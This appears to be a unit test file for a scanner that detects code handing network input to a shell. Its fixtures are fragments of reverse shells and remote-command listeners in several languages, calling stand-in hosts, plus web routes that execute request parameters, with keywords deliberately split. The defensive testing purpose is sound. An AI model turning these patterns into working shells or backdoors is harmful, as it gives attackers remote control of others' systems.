# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Programs that hand what comes in over a network to a shell (orders.py). The samples are fragments that could not work as they stand, their telling
words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import orders as O


def P(s):
    return s.replace('~~', '')


S, J = 'subpro~~cess', "require('child_pro~~cess')"
FAR = {
 'websocket': ('x.py', "import websocket," + S + "\nw=websocket.create_connection('wss://x.shop.example.app')\nwhile 1:\n    c=w.recv()\n    w.send(" + S + ".getoutput(c))"),
 'websockets': ('x.py', "import websockets," + S + "\nasync with websockets.connect('wss://x.shop.example.app') as w:\n    async for m in w:\n        " + S + ".run(m,shell=True)"),
 'websocket app': ('x.py', "import websocket," + S + "\ndef on_message(w, m):\n    d=json.loads(m)\n    " + S + ".run(d['c'],shell=True)\nwebsocket.WebSocketApp(U,on_message=on_message)"),
 'socketio': ('x.py', "import socketio," + S + "\ns=socketio.Client()\n~~@s.on('cmd')\ndef f(d):\n    " + S + ".run(d,shell=True)\ns.connect('https://x.shop.example.app')"),
 'mqtt': ('x.py', "import paho.mqtt.client as q," + S + "\ndef on_message(c,u,m):\n    " + S + ".run(m.payload.decode(),shell=True)\nc=q.Client()\nc.connect('x.shop.example.app')"),
 'mail': ('x.py', "import imaplib," + S + "\nm=imaplib.IMAP4_SSL(H)\nt,d=m.fetch(n,'(RFC822)')\nb=email.message_from_bytes(d[0][1]).get_payload()\n" + S + ".run(b,shell=True)"),
 'dns': ('x.py', "import dns.resolver,os\na=dns.resolver.resolve('c.shop.example.app','TXT')\nos.sys~~tem(a[0].strings[0].decode())"),
 'js net': ('x.js', "const cp=" + J + ";const s=net.connect(99,'203.0.113.9');s.on('data',d=>{cp.ex~~ec(d.toString(),(e,o)=>s.write(o))})"),
 'js net name': ('x.js', "const cp=" + J + ";const s=new net.Socket();s.connect(99,H);s.on('data',d=>{const c=d.toString();cp.ex~~ec(c)})"),
 'js mqtt': ('x.js', "const q=require('mqtt');const cp=" + J + ";const c=q.connect('mqtt://x.shop.example.app');c.on('message',(t,m)=>cp.ex~~ec(m.toString()))"),
 'go pipes': ('x.go', 'c,_:=net.Dial("tcp","203.0.113.9:99")\nm:=ex~~ec.Command("cmd.exe")\nm.Stdin=c\nm.Stdout=c\nm.Run()'),
 'go lines': ('x.go', 'c,_:=net.Dial("tcp",h)\nr:=bufio.NewReader(c)\nfor{\n l,_:=r.ReadString(10)\n o,_:=ex~~ec.Command("cmd","/C",l).Output()\n c.Write(o)\n}'),
 'rust': ('x.rs', 'let s=TcpStream::connect("203.0.113.9:99").unwrap();\nlet mut r=BufReader::new(s);\nr.read_line(&mut l);\nCom~~mand::new("cmd").arg("/C").arg(l).output();'),
 'cs': ('x.cs', 'var c=new TcpClient("203.0.113.9",99);var r=new StreamReader(c.GetStream());while(true){var p=new Pro~~cess();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+r.ReadLine();p.Start();}'),
 'java': ('x.java', 'Pro~~cess p=new Pro~~cessBuilder("cmd.exe").start();Socket s=new Socket(h,99);InputStream i=s.getInputStream();OutputStream o=p.getOutputStream();while(true){o.write(i.read());}')}
DOOR = {
 'flask': ('x.py', "from flask import Flask,request\nimport os\n~~@a.route('/c')\ndef f(): return os.popen(request.args['c']).read()"),
 'flask name': ('x.py', "from flask import Flask,request\nimport os\n~~@a.route('/c')\ndef f():\n    c=request.form.get('c')\n    return os.popen(c).read()"),
 'fastapi': ('x.py', "from fastapi import FastAPI\nimport " + S + "\n~~@a.get('/c')\ndef f(c: str):\n    return " + S + ".getoutput(c)"),
 'express': ('x.js', "const e=require('express')();const cp=" + J + ";e.get('/c',(q,r)=>cp.ex~~ec(q.query.c,(x,o)=>r.send(o)))"),
 'express name': ('x.js', "const e=require('express')();const {ex~~ec}=" + J + ";e.post('/c',(req,res)=>{const c=req.body.c;ex~~ec(c)})")}
OK = {
 'flask part': ('x.py', "from flask import Flask,request\nimport " + S + "\n~~@a.route('/c')\ndef f(): return " + S + ".check_output(['git','log',request.args['c']])"),
 'flask fixed': ('x.py', "from flask import Flask,request\nimport os\n~~@a.route('/c')\ndef f():\n    n=request.args['n']\n    os.sys~~tem('git pull')\n    return n"),
 'websocket shown': ('x.py', "import websocket," + S + "\nw=websocket.create_connection('wss://x.shop.example.app')\nprint(w.recv())\n" + S + ".run('git pull',shell=True)"),
 'websocket here': ('x.py', "import websocket," + S + "\nw=websocket.create_connection('ws://localhost:80')\nc=w.recv()\n" + S + ".run(c,shell=True)"),
 'mqtt lamp': ('x.py', "import paho.mqtt.client as q," + S + "\ndef on_message(c,u,m):\n    if m.payload==b'off': " + S + ".run('shutdown /s',shell=True)"),
 'js regex': ('x.js', "const s=net.connect(99,H);const cp=" + J + ";s.on('data',d=>{const m=/a(b)/.ex~~ec(d.toString());show(m)});cp.ex~~ec('git log')"),
 'express part': ('x.js', "const e=require('express')();const cp=" + J + ";e.get('/c',(q,r)=>cp.ex~~ec('git log '+q.query.n))"),
 'go server': ('x.go', 'c,_:=net.Dial("tcp",h)\nc.Write(x)\no,_:=ex~~ec.Command("git","log").Output()\nprint(o)'),
 'cs client': ('x.cs', 'var c=new TcpClient(h,99);var r=new StreamReader(c.GetStream());Show(r.ReadLine());Pro~~cess.Start("notepad.exe","a.txt");'),
 'java': ('x.java', 'Socket s=new Socket(h,99);s.getOutputStream().write(1);new Pro~~cessBuilder("git","log").start();')}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class Orders(unittest.TestCase):
    def test_what_comes_from_far_away(self):
        for k, (name, text) in FAR.items():
            with self.subTest(k):
                score, why = rate(name, text)
                self.assertGreaterEqual(score, 45)
                self.assertIn(O.REMOTE, why)

    def test_a_door_for_whoever_calls(self):
        for k, (name, text) in DOOR.items():
            with self.subTest(k):
                score, why = rate(name, text)
                self.assertGreaterEqual(score, 45)
                self.assertIn(O.DOOR, why)

    def test_the_same_inside_an_electron_program(self):
        for d, k, reason in ((FAR, 'js net', O.REMOTE), (FAR, 'js mqtt', O.REMOTE), (DOOR, 'express', O.DOOR), (OK, 'js regex', None), (OK, 'express part', None)):
            with self.subTest(k):
                app = E.AppCode()
                app.script(P(d[k][1]).encode())
                self.assertEqual(set(app.does), {reason} - {None})

    def test_ordinary_programs_get_nothing(self):
        for k, (name, text) in OK.items():
            with self.subTest(k):
                self.assertEqual(O.signs(E.ext_of(name), P(text)), [])
                self.assertLess(rate(name, text)[0], 20)

    def test_hostile_files_do_not_take_long(self):
        for k in ('websockets', 'mqtt', 'js net', 'go lines', 'cs', 'java'):
            with self.subTest(k):
                name, text = FAR[k]
                start = time.perf_counter()
                O.signs(E.ext_of(name), P(text.replace('run(', 'run(x').replace('ec(', 'ec(x')) * (1_000_000 // len(text)))
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
